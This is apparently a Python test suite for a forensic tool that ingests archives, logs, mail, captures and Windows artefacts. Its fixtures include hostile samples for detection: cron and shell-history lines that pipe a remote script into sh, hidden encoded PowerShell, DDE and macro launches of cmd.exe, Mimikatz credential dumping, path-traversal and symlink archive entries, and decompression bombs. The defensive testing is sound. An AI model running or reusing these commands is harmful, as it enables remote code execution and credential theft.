"""Files of a machine added to External data: each type has a reader, an archive gives the
rows of every file in it, and what cannot be read says why. The files here are made up."""
import gzip
import io
import json
import os
import sqlite3
import struct
import sys
import tarfile
import tempfile
import unittest
import zipfile
import zlib
from datetime import datetime, timezone
from email.message import EmailMessage
from unittest import mock

_HERE = os.path.dirname(os.path.abspath(__file__))
for _p in (_HERE, os.path.join(os.path.dirname(_HERE), "modules/backend")):
    if _p not in sys.path:
        sys.path.insert(0, _p)

import _optional_deps  # noqa: F401,E402
from services.fusion import external_logs as X, file_readers as R, file_types  # noqa: E402

T0 = datetime(2026, 12, 7, 10, tzinfo=timezone.utc)
FT = int((T0 - datetime(1601, 1, 1, tzinfo=timezone.utc)).total_seconds() * 10 ** 7)
LOG = "".join(f"2026-12-07T10:00:{i:02d}Z host=web1 user=dana src=203.0.113.50 action=login\n" for i in range(30)).encode()


def zipped(files, how=zipfile.ZIP_DEFLATED):
    b = io.BytesIO()
    with zipfile.ZipFile(b, "w", how) as z:
        for n, d in files.items():
            z.writestr(n, d)
    return b.getvalue()


def mft_record(name, parent, folder=False, zone=None):
    def attr(kind, data, stream=""):
        s = stream.encode("utf-16-le")
        at = 24 + len(s) + -len(s) % 8
        size = at + len(data) + -(at + len(data)) % 8
        return (struct.pack("<IIBBHHHIHH", kind, size, 0, len(stream), 24, 0, 0, len(data), at, 0) + s).ljust(at, b"\0") \
            .ljust(at, b"\0") + data.ljust(size - at, b"\0")
    n = name.encode("utf-16-le")
    body = attr(0x10, struct.pack("<QQQQ", FT, FT, FT, FT) + b"\0" * 16) \
        + attr(0x30, struct.pack("<QQQQQ", parent, FT, FT, FT, FT) + b"\0" * 24 + bytes([len(name), 1]) + n) \
        + attr(0x80, b"MZ") + (attr(0x80, zone, "Zone.Identifier") if zone else b"") + b"\xff\xff\xff\xff" + b"\0" * 4
    rec = bytearray((b"FILE" + struct.pack("<HHQHHHHII", 48, 3, 0, 1, 1, 56, 1 | folder << 1, 0, 1024)).ljust(56, b"\0") + body)
    rec = rec.ljust(1024, b"\0")
    for k in (1, 2):                                       # each sector's last bytes move to the header
        rec[48 + 2 * k:50 + 2 * k] = rec[k * 512 - 2:k * 512]
        rec[k * 512 - 2:k * 512] = b"\1\0"
    rec[48:50] = b"\1\0"
    return bytes(rec)


class Case(unittest.TestCase):
    def setUp(self):
        t = tempfile.TemporaryDirectory()
        self.addCleanup(t.cleanup)
        self.tmp = t.name
        for p in (mock.patch.object(X, "downloads_dir", lambda rid: os.path.join(self.tmp, rid)),
                  mock.patch.object(X, "_model", lambda *a: None), mock.patch.object(X, "_room", lambda *a: None)):
            p.start()
            self.addCleanup(p.stop)

    def file(self, name, data):
        p = os.path.join(self.tmp, "in_" + name.replace("/", "_"))
        with open(p, "wb") as f:
            f.write(data)
        return p

    def ingest(self, name, data):
        """(summary, rows) of one file, as the page adds it."""
        s = X.ingest("c", "r", self.file(name, data), "auto", lambda m, l="info": None, name)
        with open(os.path.join(self.tmp, "r", "raw_results.json")) as f:
            return s, next(iter(json.load(f).values()))

    def alerts(self, rows):
        return {(r["n"]["severity"], r["n"]["rule"]) for r in rows if r["n"].get("severity") in ("medium", "high", "critical")}


class Archives(Case):
    def test_the_page_lists_each_file_inside_while_it_is_read_and_after(self):
        seen, step = [], X._read_piece

        def read(*a, **k):
            seen.append({f["file"]: f["state"] for f in X.inside("r", {})["files"]} | X.inside_now("r"))
            return step(*a, **k)
        with mock.patch.object(X, "_read_piece", read):
            s, _ = self.ingest("case.zip", zipped({"a.log": LOG, "sub/in.zip": zipped({"c.log": LOG}), "empty": b"", "run.exe": b"MZ" + b"\0" * 99}, 0))
        self.assertEqual({"a.log": "reading", "sub/in.zip": "waiting", "run.exe": "waiting", "inside_total": 3, "inside_read": 0, "percent": 0}, seen[0])
        self.assertTrue(0 < seen[-1]["percent"] < 100)       # by the packed size of each file in the zip
        self.assertEqual("reading", seen[-1]["sub/in.zip/c.log"])
        self.assertNotIn("sub/in.zip", seen[-1])           # its own files took its place
        self.assertEqual([("a.log", "read", 30), ("sub/in.zip/c.log", "read", 30)],
                         [(f["file"], f["state"], f["rows"]) for f in s["files"] if f["file"].endswith(".log")])
        X._inside.pop("r"), X._percent.pop("r")
        self.assertEqual({"files": s["files"], "total": s["inside"]}, X.inside("r", s))
        self.assertEqual({}, X.inside_now("r"))

    def test_a_long_list_keeps_the_files_with_something_to_say(self):
        files = [{"file": str(i), "state": "read"} for i in range(X.INSIDE_KEPT + 5)] + [{"file": "bad", "state": "not read", "why": "x"}]
        self.assertEqual((X.INSIDE_KEPT, "bad"), (len(X._listed(files)), X._listed(files)[0]["file"]))

    def test_every_file_inside_is_read_with_its_own_name(self):
        t = io.BytesIO()
        with tarfile.open(fileobj=t, mode="w:gz") as tar:
            i = tarfile.TarInfo("var/log/app.log")
            i.size = len(LOG)
            tar.addfile(i, io.BytesIO(LOG))
            link = tarfile.TarInfo("etc/shadow")
            link.type, link.linkname = tarfile.SYMTYPE, "/etc/shadow"
            tar.addfile(link)
        s, rows = self.ingest("case.zip", zipped({"server.tgz": t.getvalue(), "../../tmp/x.log": LOG, "empty": b"",
                                                  "d.7z": b"7z\xbc\xaf\x27\x1c" + b"\0" * 90}))
        self.assertEqual({"server.tgz/var/log/app.log", "../../tmp/x.log", "d.7z"},
                         {r["raw"].get("_file") or r["raw"].get("file") for r in rows})
        self.assertEqual(60, sum(r["n"].get("src_ip") == "203.0.113.50" for r in rows))
        self.assertEqual([("d.7z", True)], [(x["file"], "extract it" in x["why"]) for x in s["not_read"]])
        self.assertTrue(any(r["raw"].get("sha256") for r in rows))
        self.assertEqual([], [f for f in os.listdir(os.path.join(self.tmp, "r")) if f != "raw_results.json"])

    def test_an_archive_bomb_stops_and_the_rest_is_read(self):
        with mock.patch.object(R, "BOMB_FROM", 1 << 20):
            s, rows = self.ingest("b.zip", zipped({"a.log": LOG, "zeros.log": b"0" * (40 << 20)}))
        self.assertEqual(["zeros.log"], [x["file"] for x in s["not_read"]])
        self.assertIn("times larger", s["not_read"][0]["why"])
        self.assertEqual(30, sum(r["n"].get("src_ip") == "203.0.113.50" for r in rows))

    def test_one_compressed_log_has_the_same_limit(self):
        with mock.patch.object(R, "BOMB_FROM", 1 << 20):
            for tail in (None, b"\0\0\0\0"):                     # the true size at the end, and a false one
                data = gzip.compress((b"0" * 1023 + b"\n") * (40 << 10))
                with self.subTest(tail), self.assertRaisesRegex(ValueError, "times larger"):
                    list(X.pieces(self.file("b.log.gz", data[:-4] + tail if tail else data), size=1 << 20))

    def test_a_zip_that_holds_a_document_is_an_archive(self):
        doc = zipped({"[Content_Types].xml": "<Types/>", "word/document.xml": "<w:p><w:t>hi</w:t></w:p>"}, 0)
        for data, kind in ((doc, "spreadsheet or document"), (zipped({"a/letter.docx": doc}, 0), "archive")):
            p = self.file("z.zip", data)
            self.assertEqual(kind, file_types.identify("z.zip", len(data), *R.ends(p))["type"])

    def test_a_damaged_file_keeps_its_text_and_says_so(self):
        s, rows = self.ingest("h.db", b"SQLite format 3\0" + b"\0" * 200 + b"see http://203.0.113.66/gate.php now" + b"\0" * 99)
        self.assertIn("damaged", s["not_read"][0]["why"])
        self.assertTrue([r for r in rows if "203.0.113.66" in str(r)])


class Hostile(Case):
    """Small files that froze a reader, filled the memory, or lost what stands beside them."""

    def read_beside(self, name, data):
        """What the summary says of a bad file that lies in a zip with a good log."""
        with mock.patch.object(R, "HELPER_WAIT", 5), mock.patch.object(R, "HELPER_ROWS", 20_000):
            s, rows = self.ingest("c.zip", zipped({name: data, "z.log": LOG}))
        self.assertEqual(30, sum(r["n"].get("src_ip") == "203.0.113.50" for r in rows), "the good log is read")
        return " ".join(x["why"] for x in s["not_read"])

    def test_a_settings_file_that_becomes_gigabytes(self):
        import plistlib
        x = ["a" * 50]
        for _ in range(12):
            x = [x] * 10
        self.assertIn("memory or time", self.read_beside("a.plist", plistlib.dumps(x, fmt=plistlib.FMT_BINARY)))

    def test_a_database_with_gigabytes_in_one_row(self):
        p = os.path.join(self.tmp, "g.db")
        with sqlite3.connect(p) as c:
            c.execute("create table t(a, " + ", ".join(f"g{i} generated always as (hex(zeroblob(400000000)))" for i in range(4)) + ")")
            c.execute("insert into t(a) values(1)")
        c.close()
        with open(p, "rb") as f:
            self.assertIn("memory or time", self.read_beside("g.db", f.read()))

    def test_a_table_without_end(self):
        p = os.path.join(self.tmp, "n.db")
        with sqlite3.connect(p) as c:
            c.execute("create table t(a int)")
            c.executemany("insert into t values(?)", ((i,) for i in range(30_000)))
        c.close()
        with open(p, "rb") as f:
            self.assertIn("more than 20,000 rows", self.read_beside("n.db", f.read()))

    def test_text_that_a_pattern_needs_days_for(self):
        import time
        t = time.time()
        file_types.identify("a.yaml", 999, b"Notes: x\r\n" + b"  item\r\n" * 60 + b"end", b"")
        sheet = zipped({"[Content_Types].xml": "<Types/>", "xl/workbook.xml": '<sheet name="a"/>',
                        "xl/worksheets/sheet1.xml": "<row><c r='A1'>" + "<c>" * 100_000 + "</row>"})
        self.read_beside("a.xlsx", sheet)
        self.read_beside("a.pdf", b"%PDF-1.4\n" + b"stream\n" * 200_000)
        self.assertLess(time.time() - t, 15)

    def test_a_long_name_in_a_tar(self):
        t = io.BytesIO()
        with mock.patch.object(R._Names, "left", 1 << 20), tarfile.open(fileobj=t, mode="w:gz", format=tarfile.PAX_FORMAT) as tar:
            i = tarfile.TarInfo("x" * (3 << 20))
            i.size = 1
            tar.addfile(i, io.BytesIO(b"x"))
        with mock.patch.object(R._Names, "left", 1 << 20):
            self.assertIn("too long", self.read_beside("a.tgz", t.getvalue()))

    def test_a_mail_in_a_mail_a_thousand_times(self):
        data = b"From: a@b.co\r\nTo: c@d.co\r\nSubject: x\r\n" + b"".join(
            b'Content-Type: multipart/mixed; boundary="b%d"\r\n\r\n--b%d\r\n' % (i, i) for i in range(1500))
        self.read_beside("a.eml", data)

    def test_a_name_that_is_no_text(self):
        data = zipped({"a\u00e9.log": LOG}).replace("a\u00e9".encode(), b"a\xff\xfe")
        self.assertIn("damaged", self.read_beside("b.zip", data))
        self.assertIn("damaged", self.ingest("b.zip", data)[0]["not_read"][0]["why"])

    def test_a_mail_whose_attachments_need_the_helper_too(self):
        p = os.path.join(self.tmp, "s.db")
        with sqlite3.connect(p) as c:
            c.execute("create table t(a)")
            c.execute("insert into t values('hello')")
        c.close()
        m = EmailMessage()
        m["From"], m["To"], m["Subject"] = "a@b.co", "c@d.co", "x"
        with open(p, "rb") as f:
            data = f.read()
        for i in range(2):
            m.add_attachment(data, maintype="application", subtype="x", filename=f"{i}.db")
        s, rows = self.ingest("m.eml", bytes(m))
        self.assertEqual(([], 2), (s["not_read"], sum(r["raw"].get("a") == "hello" for r in rows)))

    def test_what_stands_before_the_damage_is_kept(self):
        def broken(path, name):
            yield "text", {"text": "before"}
            raise KeyError("x")
        out = io.StringIO()
        with mock.patch.dict(R.READERS, {"picture": (broken, False)}), mock.patch.object(R.sys, "stdin", ['["picture", "p", "n"]']), \
                mock.patch.object(R.os, "fdopen", lambda *a: out), mock.patch.object(R.os, "dup"), mock.patch.object(R.os, "dup2"), \
                mock.patch.object(R, "HELPER_MEMORY", -1), mock.patch.object(R, "open", mock.mock_open(), create=True):
            R._serve()
        got = [json.loads(x) for x in out.getvalue().splitlines()]
        self.assertEqual([[["text", {"text": "before"}]], "KeyError"], [got[0]["rows"], got[1]["error"]])

    def test_a_batch_has_a_size_not_only_a_number_of_rows(self):
        part = R.Part("n", "k", sets=(("t", {"a": "x" * (1 << 20)}) for _ in range(100)))
        self.assertGreater(len(list(part.batches())), 2)

    def test_the_program_that_a_reader_started_ends_with_it(self):
        import subprocess
        import time
        h = R.Helper()
        h.p = subprocess.Popen(["sh", "-c", "sleep 98765 & echo $!; wait"], stdout=subprocess.PIPE, stdin=subprocess.PIPE,
                               text=True, start_new_session=True)
        child = int(h.p.stdout.readline())
        h.close()
        time.sleep(0.3)
        try:
            with open(f"/proc/{child}/stat") as f:
                self.assertEqual("Z", f.read().split()[2])
        except FileNotFoundError:
            pass


class Private(Case):
    def test_what_a_model_may_read(self):
        for name, text, ok in (("k.txt", "Bag Attributes\n-----BEGIN RSA " "PRIVATE KEY-----\nAA", False), ("k.ppk", "PuTTY-User-Key-File-3: x", False),
                               ("env.txt", "DB_HOST=a\nDB_PASS=b\n", False), ("web.config", "<add/>", False), ("deploy.py", "x", False),
                               ("app.log", "db_password=hunter2", False), ("conn.txt", "server db1\npassword: hunter2\n", False),
                               ("keys.txt", "id AKIAIOSFODNN7EXAMPLE", False), ("sshd.log", "Failed password for root from 203.0.113.5", True),
                               ("call.txt", "The user called us at nine and said the screen was black", True)):
            with self.subTest(name):
                self.assertEqual(ok, R.for_model(name, text))


class Types(Case):
    def test_the_file_table_gives_paths_times_and_where_a_download_came_from(self):
        zone = b"[ZoneTransfer]\r\nZoneId=3\r\nHostUrl=http://203.0.113.66/x.exe\r\n"
        recs = [mft_record(".", 5, True) if i == 5 else mft_record("Users", 5, True) if i == 6 else
                mft_record("evil.exe", 6, zone=zone) if i == 7 else b"\0" * 1024 for i in range(8)]
        rows = [r for _, r in R.rows_of("NTFS file table", self.file("mft", b"".join(recs)), "$MFT")]
        self.assertEqual("\\Users\\evil.exe", rows[-1]["file_path"])
        self.assertEqual(("2026-12-07T10:00:00", "http://203.0.113.66/x.exe", 2),
                         (rows[-1]["created_time"], rows[-1]["downloaded_from"], rows[-1]["size"]))

    def test_what_a_document_does_is_an_alert_and_what_it_says_is_not(self):
        rtf = rb"{\rtf1\ansi hello\par{\object\objemb\objupdate{\*\objclass Equation.3}{\*\objdata 01}}}"
        pdf = b"%PDF-1.4\n1 0 obj<</S/Launch/Win<</F(cmd.exe)/P(/c calc)>>>>endobj\n%%EOF"
        dde = zipped({"[Content_Types].xml": "<Types/>",
                      "word/document.xml": '<w:p><w:instrText>DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe "/k calc"</w:instrText></w:p>'})
        for name, data, sev in (("a.rtf", rtf, "high"), ("a.pdf", pdf, "high"), ("a.docx", dde, "high"),
                                ("b.rtf", rb"{\rtf1\ansi The macro runs powershell.exe -enc AAAA\par}", None)):
            with self.subTest(name):
                self.assertEqual([sev] if sev else [], [a for a, _ in self.alerts(self.ingest(name, data)[1])])

    def test_what_a_document_does_said_in_other_ways(self):
        def word(part, xml):
            return zipped({"[Content_Types].xml": "<Types/>", "word/document.xml": "<w:p/>", part: xml})
        rel = "<Relationship Id='1' Type='http://x/attachedTemplate' Target='file:///\\\\203.0.113.6\\a.dotm' TargetMode='External'/>"
        for name, data, n in (
                ("template.docx", word("word/_rels/settings.xml.rels", rel), 1),
                ("field.docx", word("word/document.xml", """<w:fldSimple w:instr='DDEAUTO c:\\cmd.exe "/c calc"'>x</w:fldSimple>"""), 1),
                ("link.xlsx", word("xl/externalLinks/externalLink1.xml", '<ddeLink ddeService="cmd" ddeTopic="/c calc">'), 1),
                ("report.docx", word("word/document.xml", "<w:p><w:t>They used a DDE field that starts powershell.exe</w:t></w:p>"), 0),
                ("office.docx", word("word/_rels/settings.xml.rels", rel.replace("203.0.113.6", "FS01")), 0),
                ("maths.rtf", rb"{\rtf1{\object{\*\objclass Equation.DSMT4}}x^2}", 0)):
            with self.subTest(name):
                self.assertEqual(n, len(self.alerts(self.ingest(name, data)[1])))

    def test_a_document_names_its_author(self):
        core = "<cp:coreProperties><dc:creator>dana</dc:creator><dcterms:created xsi:type='x'>2026-12-07T10:00:00Z</dcterms:created></cp:coreProperties>"
        _, rows = self.ingest("a.docx", zipped({"[Content_Types].xml": "<Types/>", "word/document.xml": "<w:p/>", "docProps/core.xml": core}))
        self.assertEqual(("dana", "2026-12-07T10:00:00Z"), (rows[0]["raw"]["author"], rows[0]["raw"]["created"]))

    def test_a_macro_is_judged_by_what_runs_when_the_document_opens(self):
        opens, can = "A macro starts a program when the document opens", "A macro can start a program"
        for code, want in (
                ('Sub AutoOpen()\nGo\nEnd Sub\nSub Go()\nCreateObject("WScript.Shell").Run "calc"\nEnd Sub', opens),
                ("Private Sub Document_Open()\nx = Shell(cmd, 0)\nEnd Sub", opens),
                ('Sub Workbook_BeforeClose(c)\nMe.Save\nEnd Sub\nSub Button1()\nShell "calc.exe"\nEnd Sub', can),
                ('Sub Workbook_Open()\np = CreateObject("WScript.Shell").SpecialFolders("Desktop")\nEnd Sub', None),
                ('Sub Workbook_Activate()\nx = 1\nEnd Sub\nSub Workbook_Open()\nShell "calc.exe"\nEnd Sub', opens),
                ('Private Declare PtrSafe Function Go Lib "shell32" Alias "ShellExecuteA" (a)\nSub AutoOpen()\nGo 1\nEnd Sub', opens),
                ('Sub Workbook_Open()\np = CreateObject("WScript.Shell").SpecialFolders("Desktop")\nWorkbooks.Open p\nEnd Sub', None),
                ('Sub Workbook_Open()\nMsgBox "Shell company report"\nEnd Sub', None)):
            with self.subTest(code), mock.patch.object(R, "_velo", lambda *a: iter([{"ModuleName": "m", "Code": code}])):
                got = [r["active_content"] for k, r in R._macros("p", "n") if k == "active content"]
                self.assertEqual([want] if want else [], got)

    def test_nothing_is_dropped_without_a_word(self):
        def mail(i, body="x"):
            return f"From a@b.co Mon Dec  7 10:00:00 2026\nFrom: a@b.co\nTo: c@d.co\nSubject: mail {i}\n\n{body}\n\n"
        box = (mail(1) + mail(2, "y" * (2 << 20)) + mail(3)).encode()
        self.assertEqual(3, len([r for _, r in R._mbox(self.file("m", box), "m")]))
        self.assertEqual([{"ip": "10.0.0.1", "ip_2": "10.0.0.2"}], list(R._table([["ip", "ip"], ["10.0.0.1", "10.0.0.2"]])))
        ps = "# a remark\n" * 250_000 + "Invoke-Mimikatz -DumpCreds"
        self.assertTrue(any("Invoke-Mimikatz" in r["powershell_command"] for _, r in R._script(self.file("a.ps1", ps.encode()), "a.ps1")))
        m = b"From: a@b.co\nTo: c@d.co\nSubject: Pay now\nDate: Mon, 07 Dec 2026 10:00:00 -0000\n\nhi\n"
        _, rows = self.ingest("a.eml.gz", gzip.compress(m))
        self.assertIn(("Pay now", "2026-12-07T10:00:00"), {(r["raw"].get("subject"), r["raw"].get("time")) for r in rows})

    def test_histories_databases_mail_and_captures(self):
        db = os.path.join(self.tmp, "History")
        with sqlite3.connect(db) as c:
            c.execute("create table urls(url text, last_visit_time int)")
            c.execute("insert into urls values('http://203.0.113.66/p.exe', ?)", (FT // 10,))
        c.close()
        with open(db, "rb") as f:
            _, rows = self.ingest("History", f.read())
        self.assertIn(("2026-12-07T10:00:00", "http://203.0.113.66/p.exe"), {(r["n"].get("ts"), r["n"].get("url")) for r in rows})

        _, rows = self.ingest("home/dana/.bash_history", b"#1796637600\ncurl http://203.0.113.66/x.sh | bash\n")
        self.assertEqual(("2026-12-07T10:00:00", "dana"), (rows[0]["n"]["ts"], rows[0]["n"]["user"]))
        self.assertNotIn("x.sh", rows[0]["n"].get("domains") or [])

        m = EmailMessage()
        m["From"], m["To"], m["Subject"] = "it@evil-login.net", "dana@corp.com", "Password"
        m["Date"] = "Mon, 07 Dec 2026 10:00:00 +0000"
        m.set_content("Sign in at http://evil-login.net/reset")
        m.add_attachment(zipped({"app.log": LOG}), maintype="application", subtype="zip", filename="i.zip")
        _, rows = self.ingest("m.eml", bytes(m))
        self.assertTrue([r for r in rows if str(r["raw"].get("_file", "")).endswith("i.zip/app.log")])

        def packet(dst, port, data):
            tcp = struct.pack("!HHIIBBHHH", 50001, port, 1, 1, 0x50, 0x18, 8192, 0, 0) + data
            ip = struct.pack("!BBHHHBBH4s4s", 0x45, 0, 20 + len(tcp), 1, 0, 64, 6, 0, b"\x0a\0\0\5", bytes(dst)) + tcp
            return struct.pack("<IIII", int(T0.timestamp()), 0, 14 + len(ip), 14 + len(ip)) + b"\0" * 12 + b"\x08\0" + ip
        get = b"GET /p.exe HTTP/1.1\r\nHost: evil-login.net\r\nUser-Agent: x\r\n\r\n"
        s, rows = self.ingest("t.pcap", struct.pack("<IHHiIII", 0xa1b2c3d4, 2, 4, 0, 0, 65535, 1) + packet((203, 0, 113, 66), 80, get))
        self.assertEqual(0, s["row_errors"])
        self.assertIn(("10.0.0.5", "203.0.113.66", "evil-login.net"),
                      {(r["n"].get("src_ip"), r["n"].get("dst_ip"), r["n"].get("domain")) for r in rows})
        self.assertFalse([r for r in rows if r["n"].get("host")], "a web site is no machine of the case")

    def test_what_a_machine_starts_by_itself(self):
        task = ('<?xml version="1.0" encoding="UTF-16"?><Task xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task"><Actions><Exec>'
                '<Command>powershell.exe</Command><Arguments>-w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0A</Arguments></Exec></Actions></Task>')
        for name, data, sevs in (
                ("etc/crontab", b"SHELL=/bin/sh\n17 * * * * root run-parts /etc/cron.hourly\n*/5 * * * * root curl http://203.0.113.66/x | sh\n"
                                b"@reboot /tmp/.x/run\n", ["high", "medium"]),
                ("crontab", b"* * * * * curl -s http://203.0.113.66/x | sh\n", ["high"]),
                ("Tasks/Upd", task.encode("utf-16"), ["high"]),
                ("etc/cron.d/ok", b"0 3 * * * root /usr/bin/certbot renew -q\n", [])):
            with self.subTest(name):
                self.assertEqual(sevs, [r["n"]["severity"] for r in self.ingest(name, data)[1] if r["n"].get("severity")])

    def test_a_private_key_is_kept_as_its_hash_only(self):
        _, rows = self.ingest("server.key", b"-----BEGIN " b"PRIVATE KEY-----\nTUFERVVQ\n-----END PRIVATE KEY-----\n")
        self.assertNotIn("TUFERVVQ", json.dumps(rows))
        self.assertTrue(rows[0]["raw"]["sha256"])


class Cloud(Case):
    def test_an_aws_log_names_who_made_the_request(self):
        def rec(name, who, **more):
            return {"eventTime": "2026-10-01T10:00:00Z", "eventSource": "iam.amazonaws.com", "eventName": name,
                    "sourceIPAddress": "203.0.113.5", "userIdentity": who, **more}
        arn = "arn:aws:sts::1:assumed-role/"
        recs = [rec("CreateUser", {"type": "IAMUser", "userName": "dana"}, requestParameters={"userName": "backdoor"},
                    errorCode="Client.RequestLimitExceeded"),
                rec("GetUser", {"type": "Root", "arn": "arn:aws:iam::1:root"}),
                rec("GetUser", {"type": "AssumedRole", "arn": arn + "ci/i-1", "sessionContext": {"sessionIssuer": {"userName": "ci"}}}),
                rec("GetUser", {"type": "AssumedRole", "arn": arn + "AWSReservedSSO_Admin_1/bob@corp.com",
                                "sessionContext": {"sessionIssuer": {"userName": "AWSReservedSSO_Admin_1"}}}),
                rec("Decrypt", {"type": "AWSService", "invokedBy": "ec2.amazonaws.com"})]
        s, rows = self.ingest("trail.json.gz", gzip.compress(json.dumps({"Records": recs}).encode()))
        self.assertEqual(["dana", "aws-root", "ci", "bob@corp.com", None], [r["n"].get("user") for r in rows[:5]])
        self.assertEqual("cloud", s["data_type"])
        self.assertFalse([r for r in rows if r["n"].get("domain") or r["n"].get("host")], "an API or an error code is no site")


class Events(Case):
    """A Windows event log, with the Velociraptor program's answer made up."""

    def rows(self, *events):
        def velo(vql, path, **kw):
            for eid, data in events:
                chan = data.pop("Channel", "Security")
                yield {"System": {"EventID": {"Value": eid}, "Channel": chan, "Computer": "WS1.corp.local", "EventRecordID": 1,
                                  "Provider": {"Name": "x"}, "TimeCreated": {"SystemTime": T0.timestamp() + data.pop("at", 0)}},
                       "EventData": data}
        with mock.patch.object(R, "_velo", velo), mock.patch.object(R, "_no_events", lambda p: False):
            return self.ingest("Security.evtx", b"ElfFile\0" + b"\0" * 5000)[1]

    def test_the_program_that_wrote_a_line_makes_no_edr_log(self):
        s, _ = self.ingest("auth.log", b"Dec  7 10:00:00 web1 CRON[21]: pam_unix(cron:session): session closed for user root\n" * 30)
        self.assertEqual("other", s["data_type"])

    def test_the_event_names_the_machine_and_the_person(self):
        rows = self.rows((4732, {"TargetUserName": "Administrators", "TargetDomainName": "Builtin", "SubjectUserName": "dana",
                                 "SubjectDomainName": "CORP"}),
                         (4624, {"TargetUserName": "bob", "TargetDomainName": "WS1", "SubjectUserName": "-"}),
                         (4672, {"SubjectUserName": "DWM-1", "SubjectDomainName": "Window Manager"}),
                         (6, {"DeviceName": "FileInfo", "Channel": "System"}))
        self.assertEqual(["CORP\\dana", "bob", None, None], [r["n"].get("user") for r in rows[:4]])
        self.assertEqual({"WS1.corp.local"}, {r["n"]["host"] for r in rows[:4]})

    def test_the_machine_of_a_folder(self):
        def row(ts, host, chan="System"):
            return {"TimeCreated": ts, "Computer": host, "Channel": chan}

        def saw(root, name, rows):
            m.saw(root, name, X._read_piece("", "", ("Windows event log", rows), lambda *a: None, use_model=False)[0])
        m = X._Machines()
        saw("a", "System.evtx", [row("2026-01-01T00:00:00", "WIN-SETUP"), row("2026-02-01T00:00:00", "WS1")])
        saw("a", "Setup.evtx", [row("2026-01-01T00:00:00", "WIN-SETUP", "Setup")])
        self.assertEqual("WS1", m.name("a"), "the name it had last")
        for h in ("DC1", "WS2"):
            saw("b", f"{h}_System.evtx", [row("2026-01-01T00:00:00", h)])
        self.assertIsNone(m.name("b"), "the logs of two machines in one folder")
        saw("c", "Security.evtx", [row("2026-01-01T00:00:00", "WS1.corp.local", "Security")])
        saw("c", "System.evtx", [row("2026-02-01T00:00:00", "WS1")])
        saw("c", "ForwardedEvents.evtx", [row("2026-03-01T00:00:00", "DC9", "Security")])
        self.assertEqual("WS1", m.name("c"))
        saw("d", "DC1_System.evtx", [row("2026-01-01T00:00:00", "DC1")])
        saw("d", "WS2_Security.evtx", [row("2026-01-01T00:00:00", "WS2", "Security")])
        self.assertIsNone(m.name("d"))

    def test_a_security_service_that_stops_with_the_machine_is_low(self):
        stop = {"param1": "Microsoft Defender Antivirus Service", "param2": "stopped", "Channel": "System"}
        rows = self.rows((1074, {"at": 0, "Channel": "System"}), (7036, {**stop, "at": 20}), (7036, {**stop, "at": 4000}))
        self.assertEqual(["low", "high"], [r["n"].get("severity") for r in rows if r["raw"].get("EventID") == 7036])


if __name__ == "__main__":
    unittest.main()
